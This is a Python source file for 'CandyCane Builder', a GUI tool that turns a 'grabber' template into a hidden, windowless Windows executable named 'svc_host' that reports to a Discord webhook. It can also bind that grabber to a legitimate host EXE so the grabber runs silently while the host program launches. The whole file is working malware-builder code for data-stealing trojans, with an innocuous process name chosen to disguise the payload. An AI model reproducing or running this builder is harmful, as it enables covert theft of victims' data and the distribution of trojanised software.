import os
import sys
import shutil
import subprocess
import threading
import tkinter as tk
from tkinter import ttk, messagebox, filedialog

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATE = os.path.join(SCRIPT_DIR, "grabber_template.py")
WRAPPER = os.path.join(SCRIPT_DIR, "binder_wrapper.py")
EXE_NAME = "svc_host"
BOUND_NAME = "svc_host_bound"
WEBHOOK_PREFIX = "https://discord.com/api/webhooks/"


def validate_webhook(url):
    if not url.startswith(WEBHOOK_PREFIX):
        return False
    rest = url[len(WEBHOOK_PREFIX):]
    return rest.count("/") == 1 and len(rest) > 20


def build_grabber(webhook, status_var, root):
    """Compile the grabber template into svc_host.exe. Returns path or None."""
    with open(TEMPLATE, "r", encoding="utf-8") as f:
        src = f.read().replace("__WEBHOOK_HERE__", webhook)

    tmp_payload = os.path.join(SCRIPT_DIR, "_payload_tmp.py")
    with open(tmp_payload, "w", encoding="utf-8") as f:
        f.write(src)

    workpath = os.path.join(SCRIPT_DIR, "_build_tmp")
    specpath = os.path.join(SCRIPT_DIR, "_spec_tmp")
    os.makedirs(workpath, exist_ok=True)
    os.makedirs(specpath, exist_ok=True)

    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole",
        "--name", EXE_NAME,
        "--distpath", SCRIPT_DIR,
        "--workpath", workpath,
        "--specpath", specpath,
        "--clean",
        tmp_payload,
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)

    for p in (tmp_payload,):
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass
    for d in (workpath, specpath):
        try:
            if os.path.isdir(d):
                shutil.rmtree(d, ignore_errors=True)
        except Exception:
            pass

    if result.returncode != 0:
        raise RuntimeError((result.stderr or "PyInstaller failed.")[-1500:])

    exe_path = os.path.join(SCRIPT_DIR, EXE_NAME + ".exe")
    if not os.path.exists(exe_path):
        raise RuntimeError("Grabber built but exe missing.")
    return exe_path


def build_binder(grabber_exe, host_exe, status_var, root):
    """Wrap grabber + host into one bound exe."""
    stage = os.path.join(SCRIPT_DIR, "_binder_stage")
    if os.path.isdir(stage):
        shutil.rmtree(stage, ignore_errors=True)
    os.makedirs(stage, exist_ok=True)

    grabber_copy = os.path.join(stage, "grabber.exe")
    host_copy = os.path.join(stage, "host.exe")
    shutil.copy2(grabber_exe, grabber_copy)
    shutil.copy2(host_exe, host_copy)

    workpath = os.path.join(SCRIPT_DIR, "_build_tmp")
    specpath = os.path.join(SCRIPT_DIR, "_spec_tmp")
    os.makedirs(workpath, exist_ok=True)
    os.makedirs(specpath, exist_ok=True)

    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole",
        "--name", BOUND_NAME,
        "--distpath", SCRIPT_DIR,
        "--workpath", workpath,
        "--specpath", specpath,
        "--add-data", f"{grabber_copy};.",
        "--add-data", f"{host_copy};.",
        "--clean",
        WRAPPER,
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)

    shutil.rmtree(stage, ignore_errors=True)
    shutil.rmtree(workpath, ignore_errors=True)
    shutil.rmtree(specpath, ignore_errors=True)

    if result.returncode != 0:
        raise RuntimeError((result.stderr or "Binder build failed.")[-1500:])

    out = os.path.join(SCRIPT_DIR, BOUND_NAME + ".exe")
    if not os.path.exists(out):
        raise RuntimeError("Binder built but exe missing.")
    return out


def generate(webhook, bind_path, root, status_var, btn):
    def ui_status(msg):
        root.after(0, lambda: status_var.set(msg))

    def ui_err(title, msg):
        root.after(0, lambda: messagebox.showerror(title, msg))

    def ui_ok(title, msg):
        root.after(0, lambda: messagebox.showinfo(title, msg))

    def ui_btn(state):
        root.after(0, lambda: btn.config(state=state))

    if not validate_webhook(webhook):
        ui_err("Bad webhook",
               "Paste a full Discord webhook URL.\nFormat:\n"
               "https://discord.com/api/webhooks/<id>/<token>")
        return

    if bind_path and not os.path.isfile(bind_path):
        ui_err("Host missing", f"Host exe not found:\n{bind_path}")
        return

    ui_btn("disabled")
    try:
        ui_status("Building grabber...")
        grabber = build_grabber(webhook, status_var, root)

        if bind_path:
            ui_status("Building bound exe...")
            out = build_binder(grabber, bind_path, status_var, root)
            ui_status(f"Done: {out}")
            ui_ok("Shipped",
                  f"Bound exe ready:\n{out}\n\n"
                  f"Grabber also built:\n{grabber}\n\n"
                  f"Run {os.path.basename(out)} — it fires the grabber\n"
                  f"silently and launches the host program.")
        else:
            ui_status(f"Done: {grabber}")
            ui_ok("Shipped", f"Grabber ready:\n{grabber}")
    except Exception as e:
        ui_err("Build failed", str(e))
        ui_status("Failed.")
    finally:
        ui_btn("normal")


def main():
    root = tk.Tk()
    root.title("CandyCane Builder")
    root.geometry("640x360")
    root.resizable(False, False)

    frame = ttk.Frame(root, padding=18)
    frame.pack(fill="both", expand=True)

    # --- Webhook ---
    ttk.Label(frame, text="Discord Webhook URL").pack(anchor="w")
    webhook_var = tk.StringVar()
    entry = ttk.Entry(frame, textvariable=webhook_var, width=78)
    entry.pack(fill="x", pady=(6, 14))
    entry.focus()

    # --- Bind option ---
    bind_var = tk.BooleanVar(value=False)
    bind_path_var = tk.StringVar(value="")

    bind_frame = ttk.Frame(frame)
    bind_frame.pack(fill="x", pady=(0, 10))

    chk = ttk.Checkbutton(
        bind_frame, text="Bind to another EXE (runs grabber + host)",
        variable=bind_var,
    )
    chk.pack(anchor="w")

    path_row = ttk.Frame(bind_frame)
    path_row.pack(fill="x", pady=(6, 0))

    path_entry = ttk.Entry(path_row, textvariable=bind_path_var, width=60)
    path_entry.pack(side="left", fill="x", expand=True)

    def pick_host():
        p = filedialog.askopenfilename(
            title="Pick the host EXE to bind",
            filetypes=[("Executable", "*.exe"), ("All files", "*.*")],
        )
        if p:
            bind_path_var.set(p)

    pick_btn = ttk.Button(path_row, text="Browse...", command=pick_host)
    pick_btn.pack(side="left", padx=(6, 0))

    # --- Status ---
    status_var = tk.StringVar(value="Paste webhook, hit Generate.")
    ttk.Label(frame, textvariable=status_var, foreground="gray").pack(anchor="w")

    # --- Go ---
    btn = ttk.Button(frame, text="Generate EXE", width=22)
    btn.pack(pady=18)

    def on_click():
        url = webhook_var.get().strip()
        bind = bind_path_var.get().strip() if bind_var.get() else ""
        threading.Thread(
            target=generate,
            args=(url, bind, root, status_var, btn),
            daemon=True,
        ).start()

    btn.config(command=on_click)
    root.mainloop()


if __name__ == "__main__":
    main()
